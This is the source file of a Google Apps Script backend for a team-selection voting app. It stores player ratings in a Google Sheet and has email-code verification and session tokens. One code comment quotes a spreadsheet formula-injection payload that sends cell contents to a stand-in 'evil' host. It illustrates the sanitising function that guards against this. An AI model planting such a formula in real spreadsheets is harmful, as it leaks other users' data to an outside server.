/**
 * Armador de equipos — Google Apps Script backend (reference implementation).
 *
 * Contract expected by index.html:
 *   GET  ?t=...                          -> [ { name, score, positions, primaryPosition, voterKey } ]
 *   POST { action:'sendCode',  email }   -> { ok:true } | { ok:false, error }
 *   POST { action:'verifyCode', email, code }
 *                                        -> { ok:true, email, token, voterKey } | { ok:false, error }
 *   POST { action:'vote', name, score, positions, primaryPosition, timestamp, email, token }
 *                                        -> { ok:true, updated:boolean }   (one row per voter + player slug)
 *   POST { action:'deletePlayer', name, email, token } -> { ok:true, deleted:n }
 *   POST { action:'seed', players:[{name,score,positions,primaryPosition}], email, token }
 *                                        -> { ok:true, added:n }
 *   Any write with a missing/invalid/expired session -> { ok:false, error:'unverified' }
 *
 * Deploy: Implementar > Nueva implementación > Aplicación web,
 *   Ejecutar como: Yo, Quién tiene acceso: Cualquier persona.
 * After editing, publish a NEW VERSION of the same deployment (Gestionar implementaciones >
 * editar > Versión: Nueva versión) so the /exec URL in index.html keeps working.
 */

const VOTES_SHEET = 'Votos';
const SESSIONS_SHEET = 'Sesiones';
const VOTE_HEADERS = ['timestamp', 'name', 'playerKey', 'score', 'positions', 'primaryPosition', 'voterEmail', 'voterKey'];
const SESSION_HEADERS = ['tokenHash', 'email', 'createdAt', 'expiresAt'];
const POSITIONS = ['Golero', 'Defensa', 'Medio', 'Delantero'];

const CODE_TTL_SECONDS = 10 * 60;
const CODE_MAX_ATTEMPTS = 5;
const SEND_COOLDOWN_SECONDS = 60;
const SESSION_DAYS = 30;
const SEED_VOTER_KEY = 'seed';

// ---------------------------------------------------------------------------
// Entry points
// ---------------------------------------------------------------------------
function doGet() {
  const sheet = getSheet_(VOTES_SHEET, VOTE_HEADERS);
  const { rows } = readTable_(sheet);

  // One vote per voter and player: the last row wins, so legacy duplicates never count twice.
  const byVoterAndPlayer = new Map();
  const anonymous = [];
  for (const r of rows) {
    if (!String(r.name || '').trim()) continue;
    // Never expose emails on the public GET; the opaque key is enough for the UI.
    const voterKey = r.voterEmail ? voterKeyFor_(r.voterEmail) : String(r.voterKey || '');
    const vote = {
      name: String(r.name).trim(),
      score: Number(r.score) || 3,
      positions: String(r.positions || 'Medio'),
      primaryPosition: String(r.primaryPosition || ''),
      voterKey: voterKey
    };
    if (voterKey) {
      const key = rowPlayerKey_(r) + '|' + voterKey;
      byVoterAndPlayer.delete(key);
      byVoterAndPlayer.set(key, vote);
    } else {
      anonymous.push(vote);
    }
  }
  return json_(anonymous.concat(Array.from(byVoterAndPlayer.values())));
}

function doPost(e) {
  let body;
  try {
    body = JSON.parse((e && e.postData && e.postData.contents) || '{}');
  } catch (err) {
    return json_({ ok: false, error: 'JSON inválido.' });
  }

  try {
    switch (body.action) {
      case 'sendCode': return json_(sendCode_(body));
      case 'verifyCode': return json_(verifyCode_(body));
    }

    const email = authenticate_(body);
    if (!email) return json_({ ok: false, error: 'unverified' });

    switch (body.action) {
      case 'vote': return json_(withLock_(() => vote_(body, email)));
      case 'deletePlayer': return json_(withLock_(() => deletePlayer_(body)));
      case 'seed': return json_(withLock_(() => seed_(body)));
      default: return json_({ ok: false, error: 'Acción desconocida.' });
    }
  } catch (err) {
    return json_({ ok: false, error: 'Error del servidor: ' + (err && err.message ? err.message : err) });
  }
}

// ---------------------------------------------------------------------------
// Email verification
// ---------------------------------------------------------------------------
function sendCode_(body) {
  const email = normalizeEmail_(body.email);
  if (!isValidEmail_(email)) return { ok: false, error: 'Ingresá un correo electrónico válido.' };

  const cache = CacheService.getScriptCache();
  const cooldownKey = 'cooldown:' + email;
  if (cache.get(cooldownKey)) {
    return { ok: false, error: 'Ya te enviamos un código. Esperá un minuto antes de pedir otro.' };
  }

  const code = String(Math.floor(100000 + Math.random() * 900000));
  cache.put('code:' + email, JSON.stringify({ hash: sha256Hex_(code), attempts: 0 }), CODE_TTL_SECONDS);
  cache.put(cooldownKey, '1', SEND_COOLDOWN_SECONDS);

  MailApp.sendEmail({
    to: email,
    subject: 'Tu código para votar: ' + code,
    body: 'Tu código de verificación es ' + code + '.\n\nVence en 10 minutos. Si no lo pediste, ignorá este correo.'
  });
  return { ok: true };
}

function verifyCode_(body) {
  const email = normalizeEmail_(body.email);
  const code = String(body.code || '').trim();
  if (!isValidEmail_(email) || !/^\d{6}$/.test(code)) {
    return { ok: false, error: 'Código incorrecto o vencido.' };
  }

  const cache = CacheService.getScriptCache();
  const key = 'code:' + email;
  const raw = cache.get(key);
  if (!raw) return { ok: false, error: 'Código incorrecto o vencido. Pedí uno nuevo.' };

  const entry = JSON.parse(raw);
  if (entry.attempts >= CODE_MAX_ATTEMPTS) {
    cache.remove(key);
    return { ok: false, error: 'Demasiados intentos. Pedí un código nuevo.' };
  }
  if (entry.hash !== sha256Hex_(code)) {
    entry.attempts += 1;
    cache.put(key, JSON.stringify(entry), CODE_TTL_SECONDS);
    return { ok: false, error: 'Código incorrecto o vencido.' };
  }
  cache.remove(key);

  const token = Utilities.getUuid() + Utilities.getUuid();
  const now = new Date();
  const expires = new Date(now.getTime() + SESSION_DAYS * 24 * 3600 * 1000);
  withLock_(() => {
    getSheet_(SESSIONS_SHEET, SESSION_HEADERS)
      .appendRow([sha256Hex_(token), plainText_(email), now.toISOString(), expires.toISOString()]);
  });

  // All four fields are required by the frontend; a missing voterKey triggers
  // "El Apps Script de la Sheet está desactualizado..."
  return { ok: true, email: email, token: token, voterKey: voterKeyFor_(email) };
}

function authenticate_(body) {
  const email = normalizeEmail_(body.email);
  const token = String(body.token || '');
  if (!email || !token) return null;

  const tokenHash = sha256Hex_(token);
  const cache = CacheService.getScriptCache();
  const cached = cache.get('session:' + tokenHash);
  if (cached) return cached === email ? email : null;

  const { rows } = readTable_(getSheet_(SESSIONS_SHEET, SESSION_HEADERS));
  const now = Date.now();
  for (const r of rows) {
    if (r.tokenHash === tokenHash && normalizeEmail_(r.email) === email && new Date(r.expiresAt).getTime() > now) {
      cache.put('session:' + tokenHash, email, 6 * 3600);
      return email;
    }
  }
  return null;
}

// ---------------------------------------------------------------------------
// Writes
// ---------------------------------------------------------------------------
function vote_(body, email) {
  const name = String(body.name || '').trim().replace(/\s+/g, ' ');
  if (!name) return { ok: false, error: 'Falta el nombre del jugador.' };

  const score = Math.round(Number(body.score));
  if (!(score >= 1 && score <= 5)) return { ok: false, error: 'El puntaje debe ser de 1 a 5.' };

  const positions = parsePositions_(body.positions);
  if (!positions.length) return { ok: false, error: 'Seleccioná al menos una posición.' };
  const primary = positions.indexOf(body.primaryPosition) !== -1 ? body.primaryPosition : positions[0];

  const playerKey = slugify_(name);
  const voterKey = voterKeyFor_(email);
  const sheet = getSheet_(VOTES_SHEET, VOTE_HEADERS);
  const { headers, rows } = readTable_(sheet);

  // Keep the name already stored for this player so all its rows group together.
  let canonicalName = name;
  const mine = [];
  rows.forEach((r, i) => {
    if (rowPlayerKey_(r) !== playerKey) return;
    if (canonicalName === name && r.name) canonicalName = String(r.name).trim();
    if (normalizeEmail_(r.voterEmail) === email || (r.voterKey && r.voterKey === voterKey)) mine.push(i);
  });

  const record = {
    timestamp: new Date().toISOString(),
    name: plainText_(canonicalName),
    playerKey: playerKey,
    score: score,
    positions: positions.join(', '),
    primaryPosition: primary,
    voterEmail: plainText_(email),
    voterKey: voterKey
  };
  const values = headers.map(h => (h in record ? record[h] : ''));

  if (mine.length) {
    sheet.getRange(mine[0] + 2, 1, 1, headers.length).setValues([values]);
    // One vote per person per player: drop any legacy duplicates (bottom-up keeps indexes valid).
    for (let k = mine.length - 1; k >= 1; k--) sheet.deleteRow(mine[k] + 2);
    return { ok: true, updated: true };
  }
  sheet.appendRow(values);
  return { ok: true, updated: false };
}

function deletePlayer_(body) {
  const playerKey = slugify_(body.name);
  if (!playerKey) return { ok: false, error: 'Falta el nombre del jugador.' };

  const sheet = getSheet_(VOTES_SHEET, VOTE_HEADERS);
  const { rows } = readTable_(sheet);
  let deleted = 0;
  for (let i = rows.length - 1; i >= 0; i--) {
    if (rowPlayerKey_(rows[i]) === playerKey) {
      sheet.deleteRow(i + 2);
      deleted++;
    }
  }
  return { ok: true, deleted: deleted };
}

function seed_(body) {
  const list = Array.isArray(body.players) ? body.players : [];
  const sheet = getSheet_(VOTES_SHEET, VOTE_HEADERS);
  const { headers, rows } = readTable_(sheet);
  const existing = new Set(rows.map(rowPlayerKey_));

  const toAdd = [];
  for (const p of list) {
    const name = String(p.name || '').trim();
    const key = slugify_(name);
    if (!key || existing.has(key)) continue;
    const positions = parsePositions_(p.positions);
    const pos = positions.length ? positions : ['Medio'];
    const record = {
      timestamp: new Date().toISOString(),
      name: plainText_(name),
      playerKey: key,
      score: Math.min(5, Math.max(1, Number(p.score) || 3)),
      positions: pos.join(', '),
      primaryPosition: pos.indexOf(p.primaryPosition) !== -1 ? p.primaryPosition : pos[0],
      voterEmail: '',
      voterKey: SEED_VOTER_KEY
    };
    toAdd.push(headers.map(h => (h in record ? record[h] : '')));
    existing.add(key);
  }
  if (toAdd.length) {
    sheet.getRange(sheet.getLastRow() + 1, 1, toAdd.length, headers.length).setValues(toAdd);
  }
  return { ok: true, added: toAdd.length };
}

// ---------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------
function getSheet_(name, requiredHeaders) {
  const ss = SpreadsheetApp.getActiveSpreadsheet();
  const sheet = ss.getSheetByName(name) || ss.insertSheet(name);
  if (sheet.getLastRow() === 0) {
    sheet.appendRow(requiredHeaders);
    return sheet;
  }
  // Add any missing columns so older sheets keep working.
  const lastCol = Math.max(sheet.getLastColumn(), 1);
  const current = sheet.getRange(1, 1, 1, lastCol).getValues()[0].map(String);
  const missing = requiredHeaders.filter(h => current.indexOf(h) === -1);
  if (missing.length) sheet.getRange(1, current.length + 1, 1, missing.length).setValues([missing]);
  return sheet;
}

function readTable_(sheet) {
  const lastRow = sheet.getLastRow();
  const lastCol = sheet.getLastColumn();
  if (lastRow < 1 || lastCol < 1) return { headers: [], rows: [] };
  const values = sheet.getRange(1, 1, lastRow, lastCol).getValues();
  const headers = values[0].map(String);
  const rows = values.slice(1).map(row => {
    const obj = {};
    headers.forEach((h, i) => { obj[h] = row[i]; });
    return obj;
  });
  return { headers, rows };
}

function rowPlayerKey_(r) {
  return String(r.playerKey || '') || slugify_(r.name);
}

function parsePositions_(value) {
  const seen = [];
  String(value || '').split(',').map(s => s.trim()).forEach(p => {
    if (POSITIONS.indexOf(p) !== -1 && seen.indexOf(p) === -1) seen.push(p);
  });
  return seen;
}

// Must stay identical to normalizeText()+slugify() in index.html, otherwise the
// frontend and the sheet group votes under different players.
function slugify_(str) {
  return String(str || '')
    .normalize('NFD')
    .replace(/[\u0300-\u036f]/g, '')
    .toLowerCase()
    .trim()
    .replace(/\s+/g, ' ')
    .replace(/[^a-z0-9]+/g, '-')
    .replace(/^-|-$/g, '');
}

// Sheets evaluates a written string that starts with = + - @ as a formula
// (e.g. =IMAGE("https://evil/?"&G:G) would leak other cells when the Sheet is opened).
// A leading apostrophe forces plain text and is not part of the value read back.
function plainText_(value) {
  const s = String(value == null ? '' : value);
  return /^[=+\-@\t\r]/.test(s) ? "'" + s : s;
}

function normalizeEmail_(str) {
  return String(str || '').toLowerCase().trim();
}

function isValidEmail_(email) {
  return /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email);
}

// Deterministic per email (the UI matches "my vote" by voterKey across sessions),
// but not reversible without the script secret.
function voterKeyFor_(email) {
  const sig = Utilities.computeHmacSha256Signature(normalizeEmail_(email), getSecret_());
  return 'v_' + bytesToHex_(sig).slice(0, 24);
}

function getSecret_() {
  const props = PropertiesService.getScriptProperties();
  let secret = props.getProperty('VOTER_KEY_SECRET');
  if (!secret) {
    secret = Utilities.getUuid() + Utilities.getUuid();
    props.setProperty('VOTER_KEY_SECRET', secret);
  }
  return secret;
}

function sha256Hex_(text) {
  return bytesToHex_(Utilities.computeDigest(Utilities.DigestAlgorithm.SHA_256, String(text), Utilities.Charset.UTF_8));
}

function bytesToHex_(bytes) {
  return bytes.map(b => ('0' + (b & 0xff).toString(16)).slice(-2)).join('');
}

function withLock_(fn) {
  const lock = LockService.getScriptLock();
  lock.waitLock(20000);
  try {
    return fn();
  } finally {
    lock.releaseLock();
  }
}

function json_(obj) {
  return ContentService.createTextOutput(JSON.stringify(obj)).setMimeType(ContentService.MimeType.JSON);
}
